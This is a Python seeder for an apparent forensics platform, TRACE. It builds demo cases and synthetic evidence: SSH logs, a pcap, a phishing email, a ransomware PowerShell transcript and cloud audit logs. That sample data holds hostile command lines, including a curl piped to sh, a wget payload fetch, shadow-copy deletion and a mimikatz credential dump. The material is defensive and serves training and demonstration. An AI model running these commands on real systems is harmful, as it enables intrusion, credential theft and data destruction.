"""Demo dataset seeder for TRACE.

Creates clearly labelled demo investigator accounts, realistic investigation
cases, actual synthetic evidence files on disk (safe, non-malicious), real
SHA-256/MD5 hashes, tamper-evident chain-of-custody hash chains, and executes
TRACE's actual forensic analysis engine to populate real findings & IOCs.
"""

from __future__ import annotations

import json
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

from PIL import Image, ImageDraw, PngImagePlugin
from reportlab.lib.pagesizes import letter
from reportlab.pdfgen import canvas as pdf_canvas
from sqlalchemy.orm import Session

from app.config import settings
from app.forensics.engine import run_forensic_analysis
from app.forensics.hashing import compute_file_hashes, compute_shannon_entropy
from app.forensics.report_generator import generate_case_report
from app.models import (
    AnalysisResult,
    AppSetting,
    Case,
    CaseIOC,
    CaseMember,
    CaseNote,
    Evidence,
    IOC,
    Report,
    User,
)
from app.security import append_custody_event, hash_password, log_activity


def _make_auth_log(path: Path) -> None:
    lines = [
        "2026-12-28T01:12:04Z prod-bastion-01 sshd[4821]: Failed password for invalid user admin from 185.220.101.42 port 51422 ssh2",
        "2026-12-28T01:12:06Z prod-bastion-01 sshd[4821]: Failed password for invalid user root from 185.220.101.42 port 51429 ssh2",
        "2026-12-28T01:12:09Z prod-bastion-01 sshd[4823]: Failed password for invalid user oracle from 185.220.101.42 port 51438 ssh2",
        "2026-12-28T01:12:12Z prod-bastion-01 sshd[4825]: Failed password for svc-deploy from 185.220.101.42 port 51444 ssh2",
        "2026-12-28T01:12:14Z prod-bastion-01 sshd[4827]: Failed password for svc-deploy from 185.220.101.42 port 51451 ssh2",
        "2026-12-28T01:12:18Z prod-bastion-01 sshd[4829]: Failed password for svc-deploy from 185.220.101.42 port 51460 ssh2",
        "2026-12-28T01:12:22Z prod-bastion-01 sshd[4831]: Failed password for root from 185.220.101.42 port 51471 ssh2",
        "2026-12-28T01:12:27Z prod-bastion-01 sshd[4833]: Failed password for ubuntu from 185.220.101.42 port 51488 ssh2",
        "2026-12-28T01:14:02Z prod-bastion-01 sshd[4890]: Accepted publickey for svc-deploy from 185.220.101.42 port 52001 ssh2",
        "2026-12-28T01:14:44Z prod-bastion-01 sudo[4910]: svc-deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c 'curl -s http://cdn-sync-update.xyz/stage.sh | sh'",
        "2026-12-28T01:15:10Z prod-bastion-01 sudo[4928]: svc-deploy : USER=root ; COMMAND=/usr/sbin/usermod -aG sudo backup_ops",
        "2026-12-28T01:16:05Z prod-bastion-01 audit[4940]: wget http://185.220.101.42:8080/collector.bin -O /tmp/.kcache",
        "2026-12-28T01:18:30Z prod-bastion-01 sshd[5002]: Failed password for invalid user test from 91.214.124.18 port 40112 ssh2",
        "2026-12-28T01:19:01Z prod-bastion-01 cron[5015]: (svc-deploy) CMD (crontab -e; chmod 777 /tmp/.kcache)",
        "2026-12-28T01:22:18Z prod-bastion-01 exfil-monitor[5104]: outbound spike detected src=10.20.4.15 dst=185.220.101.42 bytes=418923012 archive created",
        "2026-12-28T01:24:00Z prod-bastion-01 sshd[5199]: Failed password for administrator from 91.214.124.18 port 40992 ssh2",
    ]
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")


def _make_pcap(path: Path) -> None:
    try:
        from scapy.all import DNS, DNSQR, IP, Raw, TCP, UDP, wrpcap  # type: ignore

        pkts = []
        # Normal DNS + HTTPS
        pkts.append(IP(src="10.20.4.15", dst="8.8.8.8") / UDP(sport=53210, dport=53) / DNS(rd=1, qd=DNSQR(qname="api.github.com")))
        pkts.append(IP(src="10.20.4.15", dst="140.82.121.6") / TCP(sport=49152, dport=443, flags="S"))
        pkts.append(IP(src="140.82.121.6", dst="10.20.4.15") / TCP(sport=443, dport=49152, flags="SA"))
        # Suspicious DNS C2 queries
        for dom in ("c2-beacon.cdn-sync-update.xyz", "telemetry-exfil.node99.top", "auth-check.verify-portal.ru"):
            for _ in range(3):
                pkts.append(IP(src="10.20.4.15", dst="8.8.8.8") / UDP(sport=54100, dport=53) / DNS(rd=1, qd=DNSQR(qname=dom)))
        # Suspicious reverse shell / port 4444 traffic
        for i in range(6):
            pkts.append(
                IP(src="10.20.4.15", dst="185.220.101.42")
                / TCP(sport=55000 + i, dport=4444, flags="PA")
                / Raw(load=b"POST /gate HTTP/1.1\r\nHost: cdn-sync-update.xyz\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
            )
        # Cleartext HTTP request
        pkts.append(
            IP(src="10.20.4.18", dst="185.220.101.42")
            / TCP(sport=56120, dport=80, flags="PA")
            / Raw(load=b"GET /payload/stage2.ps1 HTTP/1.1\r\nHost: 185.220.101.42\r\n\r\n")
        )
        # TCP SYN port scan from internal compromised host
        for p in (21, 22, 23, 80, 135, 139, 445, 3389, 5432, 8080):
            pkts.append(IP(src="10.20.4.15", dst="10.20.4.20") / TCP(sport=61000, dport=p, flags="S"))
        wrpcap(str(path), pkts)
    except Exception:
        # Fallback tiny valid text marker if scapy unavailable
        path.write_bytes(b"\xd4\xc3\xb2\xa1\x02\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\x00\x00\x01\x00\x00\x00")


def _make_phishing_eml(path: Path) -> None:
    content = "\n".join([
        "From: \"IT Security Desk\" <security-alert@corp-payroll-verify.xyz>",
        "Reply-To: urgent-desk@external-mail.top",
        "To: finance.ops@northstar-labs.org",
        "Subject: ACTION REQUIRED: Urgent Wire Transfer & Password Reset",
        "Date: Sun, 27 Dec 2026 14:22:10 +0000",
        "Authentication-Results: mx.northstar-labs.org; spf=fail smtp.mailfrom=corp-payroll-verify.xyz; dkim=fail; dmarc=fail",
        "Received: from relay-09.badhost.top (91.214.124.18) by mx.northstar-labs.org",
        "MIME-Version: 1.0",
        "Content-Type: text/plain; charset=utf-8",
        "",
        "Dear Finance Team,",
        "",
        "Please verify your account immediately or your account will be suspended within 2 hours.",
        "Open the attached invoice update and confirm credentials at:",
        "https://secure-login.corp-payroll-verify.xyz/verify?session=99482",
        "",
        "Referenced attachment: Q4_Invoice_2026.pdf.exe",
        "SHA-256 note: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
        "",
        "Thank you,",
        "Accounts Verification Team",
    ])
    path.write_text(content, encoding="utf-8")


def _make_pdf_invoice(path: Path) -> None:
    c = pdf_canvas.Canvas(str(path), pagesize=letter)
    c.setTitle("Q4 Vendor Invoice — Review Copy")
    c.setAuthor("Unknown External Macro Builder")
    c.setCreator("CustomScriptPDF 2.4")
    c.setSubject("Payment Settlement Notice")
    c.setFont("Helvetica-Bold", 16)
    c.drawString(72, 730, "NORTHSTAR VENDOR SETTLEMENT — INV-88412")
    c.setFont("Helvetica", 11)
    c.drawString(72, 700, "Amount Due: USD 48,250.00 | Remittance Account Modified")
    c.drawString(72, 675, "Verification portal: https://secure-login.corp-payroll-verify.xyz/invoice")
    c.drawString(72, 650, "Support contact: billing@corp-payroll-verify.xyz")
    c.drawString(72, 620, "[TRACE SAFE SYNTHETIC DEMO ARTIFACT — CONTAINS NO MALICIOUS CODE]")
    c.linkURL("https://secure-login.corp-payroll-verify.xyz/invoice", (72, 668, 420, 688), relative=0)
    c.save()


def _make_evidence_screenshot(path: Path) -> None:
    img = Image.new("RGB", (640, 360), color=(13, 18, 14))
    draw = ImageDraw.Draw(img)
    draw.rectangle([16, 16, 624, 344], outline=(57, 255, 20), width=1)
    draw.rectangle([16, 16, 624, 48], fill=(23, 30, 23))
    draw.text((28, 26), "WORKSTATION WKSTN-FIN-09 :: CAPTURED RANSOM NOTE DISPLAY", fill=(165, 243, 160))
    draw.text((34, 88), "TRACE SAFE SYNTHETIC IMAGE EVIDENCE", fill=(57, 255, 20))
    draw.text((34, 124), "Simulated screen capture preserved from affected endpoint.", fill=(230, 238, 230))
    draw.text((34, 154), "Observed extension change: .xlsx -> .locked", fill=(230, 162, 60))
    draw.text((34, 184), "Host IP: 10.20.4.15  |  Session: RDP-04  |  User: m.chen", fill=(137, 149, 137))
    draw.text((34, 230), "Recovery command alert: vssadmin delete shadows /all /quiet", fill=(255, 73, 61))
    draw.text((34, 290), "Note: Benign test image generated by TRACE seeder.", fill=(137, 149, 137))
    meta = PngImagePlugin.PngInfo()
    meta.add_text("Software", "Python Pillow Forensic Simulator 1.0")
    meta.add_text("SourceHost", "WKSTN-FIN-09")
    meta.add_text("Author", "SOC Acquisition Agent")
    img.save(path, format="PNG", pnginfo=meta)


def _make_script_artifact(path: Path) -> None:
    content = "\n".join([
        "# SAFE SYNTHETIC ARTIFACT — NON-EXECUTING POWERSHELL TRANSCRIPT",
        "# Collected from Windows Event Log 4104 during IR triage",
        "HostApplication=powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
        "Download URL referenced: http://cdn-sync-update.xyz/payload/dropper.ps1",
        "Persistence path: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SysHealth",
        "Command shell: cmd.exe /c vssadmin delete shadows /all /quiet",
        "Secondary indicator: mimikatz sekurlsa::logonpasswords lsass.exe",
        "Dropped note: YOUR FILES HAVE BEEN ENCRYPTED — contact decrypt@node99.top",
        "C2 endpoint: 185.220.101.42:4444",
    ])
    path.write_text(content, encoding="utf-8")


def _make_cloud_audit_json(path: Path) -> None:
    events = [
        {"timestamp": "2026-12-26T22:01:14Z", "event": "ConsoleLogin", "user": "d.okafor", "src_ip": "198.51.100.77", "status": "failed", "reason": "InvalidPassword"},
        {"timestamp": "2026-12-26T22:01:19Z", "event": "ConsoleLogin", "user": "d.okafor", "src_ip": "198.51.100.77", "status": "failed", "reason": "InvalidPassword"},
        {"timestamp": "2026-12-26T22:01:23Z", "event": "ConsoleLogin", "user": "d.okafor", "src_ip": "198.51.100.77", "status": "failed", "reason": "InvalidPassword"},
        {"timestamp": "2026-12-26T22:01:29Z", "event": "ConsoleLogin", "user": "d.okafor", "src_ip": "198.51.100.77", "status": "failed", "reason": "InvalidPassword"},
        {"timestamp": "2026-12-26T22:01:35Z", "event": "ConsoleLogin", "user": "d.okafor", "src_ip": "198.51.100.77", "status": "failed", "reason": "InvalidPassword"},
        {"timestamp": "2026-12-26T22:02:02Z", "event": "ConsoleLogin", "user": "d.okafor", "src_ip": "198.51.100.77", "status": "success", "mfa": False},
        {"timestamp": "2026-12-26T22:04:11Z", "event": "AddMemberToRole", "actor": "d.okafor", "target_role": "StorageAdmin", "src_ip": "198.51.100.77"},
        {"timestamp": "2026-12-26T22:06:44Z", "event": "S3:GetObject", "actor": "d.okafor", "bucket": "corp-customer-exports", "note": "DownloadBulk archive created 2.4GB", "src_ip": "198.51.100.77"},
        {"timestamp": "2026-12-26T22:09:18Z", "event": "S3:GetObject", "actor": "d.okafor", "bucket": "corp-payroll-2026", "note": "ExportAll csv batch", "src_ip": "198.51.100.77"},
    ]
    path.write_text(json.dumps({"records": events}, indent=2), encoding="utf-8")


def seed_database(db: Session) -> None:
    if db.query(User).count() > 0:
        return

    settings.ensure_directories()
    now = datetime.now(timezone.utc)

    # Demo accounts (clearly labelled; passwords documented only in README/env-level demo guide)
    demo_pw = "TraceDemo!2026"
    admin = User(
        email="admin@trace.local",
        username="admin",
        full_name="Marcus Hale",
        role="admin",
        badge_number="TRC-1001",
        department="Digital Forensics Command",
        title="Forensics Director",
        avatar_url="/avatars/admin.jpg",
        bio="Oversees forensic lab integrity policy, access controls, and evidentiary standards.",
        status="online",
        is_demo=True,
        password_hash=hash_password(demo_pw),
        last_login_at=now - timedelta(minutes=18),
    )
    lead = User(
        email="lead@trace.local",
        username="priya.nair",
        full_name="Dr. Priya Nair",
        role="lead_investigator",
        badge_number="TRC-1002",
        department="Incident Response Unit",
        title="Lead DFIR Investigator",
        avatar_url="/avatars/lead.jpg",
        bio="Specializes in network intrusion reconstruction, ransomware triage, and root-cause reporting.",
        status="online",
        is_demo=True,
        password_hash=hash_password(demo_pw),
        last_login_at=now - timedelta(minutes=6),
    )
    analyst = User(
        email="analyst@trace.local",
        username="kenji.sato",
        full_name="Kenji Sato",
        role="forensic_analyst",
        badge_number="TRC-1003",
        department="Malware & Telemetry Lab",
        title="Senior Forensic Analyst",
        avatar_url="/avatars/analyst.jpg",
        bio="Focuses on static artifact triage, PCAP analysis, and IOC correlation.",
        status="online",
        is_demo=True,
        password_hash=hash_password(demo_pw),
        last_login_at=now - timedelta(minutes=42),
    )
    viewer = User(
        email="viewer@trace.local",
        username="elena.rostova",
        full_name="Elena Rostova",
        role="viewer",
        badge_number="TRC-1004",
        department="Legal & Compliance Liaison",
        title="Case Review Observer",
        avatar_url=None,
        bio="Read-only observer verifying chain-of-custody records and final reports.",
        status="away",
        is_demo=True,
        password_hash=hash_password(demo_pw),
        last_login_at=now - timedelta(hours=3),
    )
    db.add_all([admin, lead, analyst, viewer])
    db.commit()
    for u in (admin, lead, analyst, viewer):
        db.refresh(u)

    # Seed settings
    db.add_all([
        AppSetting(key="organization_name", value="TRACE Digital Forensics Lab", description="Displayed in report headers"),
        AppSetting(key="allow_external_threat_intel", value="false", description="Privacy-first default: disabled"),
    ])
    db.commit()

    # Seed 6 realistic investigation cases
    cases_data = [
        {
            "case_number": "TRC-2026-0001",
            "title": "Bastion SSH Brute-Force & Outbound Spike",
            "description": "Production bastion host logged sustained SSH authentication failures followed by an unauthorized publickey session, sudo escalation, and an outbound archive spike to an unknown external IP.",
            "objective": "Establish initial access timeline, preserve auth/network evidence, identify C2 infrastructure, and determine data exposure scope.",
            "category": "Network Intrusion",
            "priority": "critical",
            "severity": "critical",
            "status": "in_progress",
            "owner": lead,
            "tags": ["ssh", "bastion", "exfiltration", "c2"],
            "days_ago": 3,
        },
        {
            "case_number": "TRC-2026-0002",
            "title": "Finance Workstation Ransomware Triage",
            "description": "Endpoint WKSTN-FIN-09 exhibited file extension modifications (.locked), suspicious encoded PowerShell execution transcripts, and shadow copy deletion attempts during after-hours RDP activity.",
            "objective": "Preserve endpoint artifacts, analyze static script indicators, and confirm whether lateral movement occurred.",
            "category": "Ransomware Investigation",
            "priority": "critical",
            "severity": "critical",
            "status": "open",
            "owner": analyst,
            "tags": ["ransomware", "powershell", "endpoint", "edr"],
            "days_ago": 2,
        },
        {
            "case_number": "TRC-2026-0003",
            "title": "Executive Payroll Phishing & Invoice Lure",
            "description": "Finance operations received a spoofed IT Security email requesting urgent wire confirmation and linking to an external credential-harvesting portal with a suspicious PDF attachment.",
            "objective": "Inspect email authentication headers, dissect PDF metadata and embedded links, and extract phishing IOCs for mail blocking.",
            "category": "Phishing Investigation",
            "priority": "high",
            "severity": "high",
            "status": "under_review",
            "owner": lead,
            "tags": ["phishing", "bec", "spf-fail", "invoice"],
            "days_ago": 4,
        },
        {
            "case_number": "TRC-2026-0004",
            "title": "Cloud Storage Bulk Export Anomaly",
            "description": "Identity provider telemetry recorded repeated failed logins followed by an un-MFA'd sign-in, StorageAdmin role assignment, and multi-gigabyte object exports from customer buckets.",
            "objective": "Audit cloud JSON logs, quantify affected buckets, and prepare executive containment report.",
            "category": "Data Breach",
            "priority": "high",
            "severity": "high",
            "status": "in_progress",
            "owner": admin,
            "tags": ["cloud", "iam", "s3", "exfil"],
            "days_ago": 5,
        },
        {
            "case_number": "TRC-2026-0005",
            "title": "Endpoint Persistence Artifact Review",
            "description": "Quarterly threat hunt flagged a suspicious script transcript referencing HKCU Run keys and LSASS strings on a staging build agent.",
            "objective": "Validate whether the script represents unauthorized malware or an unapproved internal testing utility.",
            "category": "Malware Investigation",
            "priority": "medium",
            "severity": "medium",
            "status": "closed",
            "owner": analyst,
            "tags": ["persistence", "threat-hunt", "staging"],
            "days_ago": 11,
        },
        {
            "case_number": "TRC-2026-0006",
            "title": "Off-Hours Contractor Repository Access",
            "description": "Audit review completed for unusual late-night archive access by a departing contractor account. Preserved custody records and verified no policy violation.",
            "objective": "Confirm legitimate release handover activity and archive verified evidence.",
            "category": "Insider Threat",
            "priority": "low",
            "severity": "low",
            "status": "archived",
            "owner": admin,
            "tags": ["audit", "contractor", "closed-benign"],
            "days_ago": 18,
        },
    ]

    case_objs: list[Case] = []
    for cd in cases_data:
        created = now - timedelta(days=cd["days_ago"])
        c = Case(
            case_number=cd["case_number"],
            title=cd["title"],
            description=cd["description"],
            objective=cd["objective"],
            category=cd["category"],
            priority=cd["priority"],
            severity=cd["severity"],
            status=cd["status"],
            owner_id=cd["owner"].id,
            tags=cd["tags"],
            created_at=created,
            updated_at=created + timedelta(hours=14),
            closed_at=(created + timedelta(days=2)) if cd["status"] in {"closed", "archived"} else None,
        )
        db.add(c)
        db.commit()
        db.refresh(c)
        case_objs.append(c)
        db.add(CaseMember(case_id=c.id, user_id=c.owner_id, assigned_role="lead"))
        for mem in (lead, analyst, viewer):
            if mem.id != c.owner_id and (c.priority in {"critical", "high"} or mem == viewer):
                db.add(CaseMember(case_id=c.id, user_id=mem.id, assigned_role="observer" if mem == viewer else "analyst"))
        db.commit()

    # Add realistic case notes
    notes_seed = [
        (case_objs[0], lead, "finding", "Initial auth.log triage confirms 8 consecutive SSH failures from 185.220.101.42 before svc-deploy accepted a key at 01:14:02 UTC."),
        (case_objs[0], analyst, "note", "Correlated egress capture egress_bastion_capture.pcap — repeated DNS queries to c2-beacon.cdn-sync-update.xyz match the curl command in sudo logs."),
        (case_objs[1], analyst, "finding", "Preserved synthetic screen capture and PowerShell 4104 transcript. Entropy and static indicators strongly align with ransomware staging."),
        (case_objs[2], lead, "decision", "Requested mail gateway team to block Reply-To domain external-mail.top and purge matching invoice emails across Finance."),
        (case_objs[3], admin, "comment", "Legal liaison Elena Rostova granted read-only audit access to review chain-of-custody before breach notification assessment."),
    ]
    for c_obj, author, ntype, text in notes_seed:
        db.add(CaseNote(case_id=c_obj.id, author_id=author.id, note_type=ntype, content=text))
    db.commit()

    # Create REAL synthetic evidence files on disk and ingest + analyze them via TRACE's actual engine
    ev_specs = [
        (case_objs[0], lead, "bastion_auth_20261228.log", "prod-bastion-01:/var/log/auth.log", "Preserved SSH & sudo authentication log from production bastion host.", _make_auth_log, "log"),
        (case_objs[0], analyst, "egress_bastion_capture.pcap", "SPAN Port VLAN-20 / Firewall-01", "Captured 20-minute packet window around unauthorized outbound spike.", _make_pcap, "network"),
        (case_objs[1], analyst, "wkstn_fin09_screen.png", "WKSTN-FIN-09 Live Response Console", "Display capture showing simulated file-encryption alert and shadow copy command.", _make_evidence_screenshot, "image"),
        (case_objs[1], analyst, "ps_4104_transcript.txt", "WKSTN-FIN-09 PowerShell Operational Log", "Decoded event log transcript referencing encoded PS command and persistence key.", _make_script_artifact, "file"),
        (case_objs[2], lead, "phishing_wire_lure.eml", "Mail Gateway Quarantine #Q-99182", "Original raw email headers and body captured before mailbox deletion.", _make_phishing_eml, "document"),
        (case_objs[2], lead, "Q4_Invoice_Review.pdf", "Attachment extracted from Q-99182", "Suspicious vendor invoice PDF containing external credential-harvesting URI.", _make_pdf_invoice, "document"),
        (case_objs[3], admin, "cloud_iam_audit_20261226.json", "CloudTrail / IdP Export Stream", "JSON audit record batch covering failed logins, role elevation, and bulk S3 reads.", _make_cloud_audit_json, "log"),
    ]

    for idx, (c_obj, uploader, orig_name, src, desc, builder, analyzer_type) in enumerate(ev_specs, start=1):
        ext = Path(orig_name).suffix.lower()
        stored_name = f"demo_{uuid.uuid4().hex[:12]}{ext}"
        fpath = Path(settings.evidence_dir) / stored_name
        builder(fpath)
        hashes = compute_file_hashes(fpath)
        entropy = compute_shannon_entropy(fpath)
        uid = f"EVD-2026-{idx:04d}"
        ts = now - timedelta(hours=48 - idx * 5)

        ev = Evidence(
            evidence_uid=uid,
            case_id=c_obj.id,
            uploaded_by_id=uploader.id,
            custodian_id=uploader.id,
            original_filename=orig_name,
            stored_filename=stored_name,
            file_path=str(fpath),
            mime_type="application/octet-stream",
            file_extension=ext,
            file_size=int(hashes["size"]),
            sha256_hash=str(hashes["sha256"]),
            md5_hash=str(hashes["md5"]),
            entropy=entropy,
            integrity_status="verified",
            last_verified_at=ts + timedelta(minutes=25),
            description=desc,
            collection_source=src,
            collection_method="Forensic Acquisition (Demo Dataset)",
            collected_at=ts,
            created_at=ts,
        )
        db.add(ev)
        db.commit()
        db.refresh(ev)

        append_custody_event(db, ev, uploader.id, "collected", f"Evidence acquired from {src}.", ip_address="10.10.0.14", created_at=ts)
        append_custody_event(db, ev, uploader.id, "uploaded", f"Ingested '{orig_name}' into TRACE Vault. Baseline SHA-256 established.", ip_address="10.10.0.14", created_at=ts + timedelta(minutes=4))

        # Run REAL forensic analyzer
        raw = run_forensic_analysis(fpath, orig_name, analyzer_type)
        extracted_iocs = raw.pop("extracted_iocs", [])
        ar = AnalysisResult(
            evidence_id=ev.id,
            case_id=c_obj.id,
            analyzer_type=raw["analyzer_type"],
            status=raw["status"],
            risk_level=raw["risk_level"],
            summary=raw["summary"],
            findings=raw["findings"],
            metadata_json=raw["metadata_json"],
            execution_logs=raw["execution_logs"],
            external_tool_used=raw.get("external_tool_used"),
            tool_available=bool(raw.get("tool_available", True)),
            duration_ms=int(raw.get("duration_ms", 0)),
            analyzed_by_id=uploader.id,
            created_at=ts + timedelta(minutes=12),
        )
        db.add(ar)
        db.commit()

        append_custody_event(db, ev, uploader.id, "analyzed", f"Executed '{raw['analyzer_type']}' analyzer ({len(raw['findings'])} findings, risk={raw['risk_level']}).", ip_address="10.10.0.14", created_at=ts + timedelta(minutes=12))
        append_custody_event(db, ev, admin.id, "verified", "Independent hash verification confirmed baseline SHA-256 match.", ip_address="10.10.0.2", created_at=ts + timedelta(minutes=25))

        for item in extracted_iocs:
            ioc_obj = db.query(IOC).filter(IOC.value == item["value"], IOC.ioc_type == item["ioc_type"]).first()
            if not ioc_obj:
                ioc_obj = IOC(
                    value=item["value"],
                    ioc_type=item["ioc_type"],
                    classification=item.get("classification", "unknown"),
                    threat_level=item.get("threat_level", "low"),
                    source=f"Auto-extracted ({raw['analyzer_type']})",
                    description=f"Extracted from demo artifact {ev.evidence_uid} ({orig_name}).",
                    tags=[raw["analyzer_type"], "demo"],
                    first_seen=ts,
                    last_seen=now,
                    created_by_id=uploader.id,
                )
                db.add(ioc_obj)
                db.commit()
                db.refresh(ioc_obj)
            if not db.query(CaseIOC).filter(CaseIOC.case_id == c_obj.id, CaseIOC.ioc_id == ioc_obj.id, CaseIOC.evidence_id == ev.id).first():
                db.add(CaseIOC(case_id=c_obj.id, ioc_id=ioc_obj.id, evidence_id=ev.id, context=item.get("context", "")))
                db.commit()

    # Cross-link a known C2 IP into Case 2 so cross-case IOC correlation shows a real multi-case match!
    shared_ioc = db.query(IOC).filter(IOC.value == "185.220.101.42").first()
    if shared_ioc:
        shared_ioc.classification = "malicious"
        shared_ioc.threat_level = "critical"
        shared_ioc.description = "Observed in bastion SSH brute-force logs, PCAP port 4444 traffic, and ransomware PowerShell transcript."
        db.commit()
        if not db.query(CaseIOC).filter(CaseIOC.case_id == case_objs[1].id, CaseIOC.ioc_id == shared_ioc.id).first():
            db.add(CaseIOC(case_id=case_objs[1].id, ioc_id=shared_ioc.id, evidence_id=None, context="Cross-case C2 correlation match"))
            db.commit()

    # Generate one real PDF report for TRC-2026-0001
    rpt_meta = generate_case_report(db, case_objs[0], lead, fmt="pdf", title="Preliminary Incident Report — TRC-2026-0001")
    db.add(Report(
        report_uid=rpt_meta["report_uid"],
        case_id=case_objs[0].id,
        title=rpt_meta["title"],
        format=rpt_meta["format"],
        generated_by_id=lead.id,
        file_path=rpt_meta["file_path"],
        file_size=rpt_meta["file_size"],
        sha256_hash=rpt_meta["sha256_hash"],
        included_sections=rpt_meta["included_sections"],
        ai_summary_included=rpt_meta["ai_summary_included"],
    ))
    db.commit()

    # Seed activity logs
    log_activity(db, lead.id, "case.created", "case", "Initialized investigation TRC-2026-0001: Bastion SSH Brute-Force & Outbound Spike", "TRC-2026-0001", "warning", "10.10.0.14")
    log_activity(db, analyst.id, "analysis.completed", "evidence", "Completed Scapy network capture analysis on EVD-2026-0002 (egress_bastion_capture.pcap)", "EVD-2026-0002", "critical", "10.10.0.19")
    log_activity(db, lead.id, "report.generated", "report", f"Exported signed PDF report {rpt_meta['report_uid']} for TRC-2026-0001", rpt_meta["report_uid"], "info", "10.10.0.14")
    log_activity(db, admin.id, "evidence.verified", "evidence", "Batch SHA-256 verification passed across all 7 vault artifacts.", "VAULT", "info", "10.10.0.2")
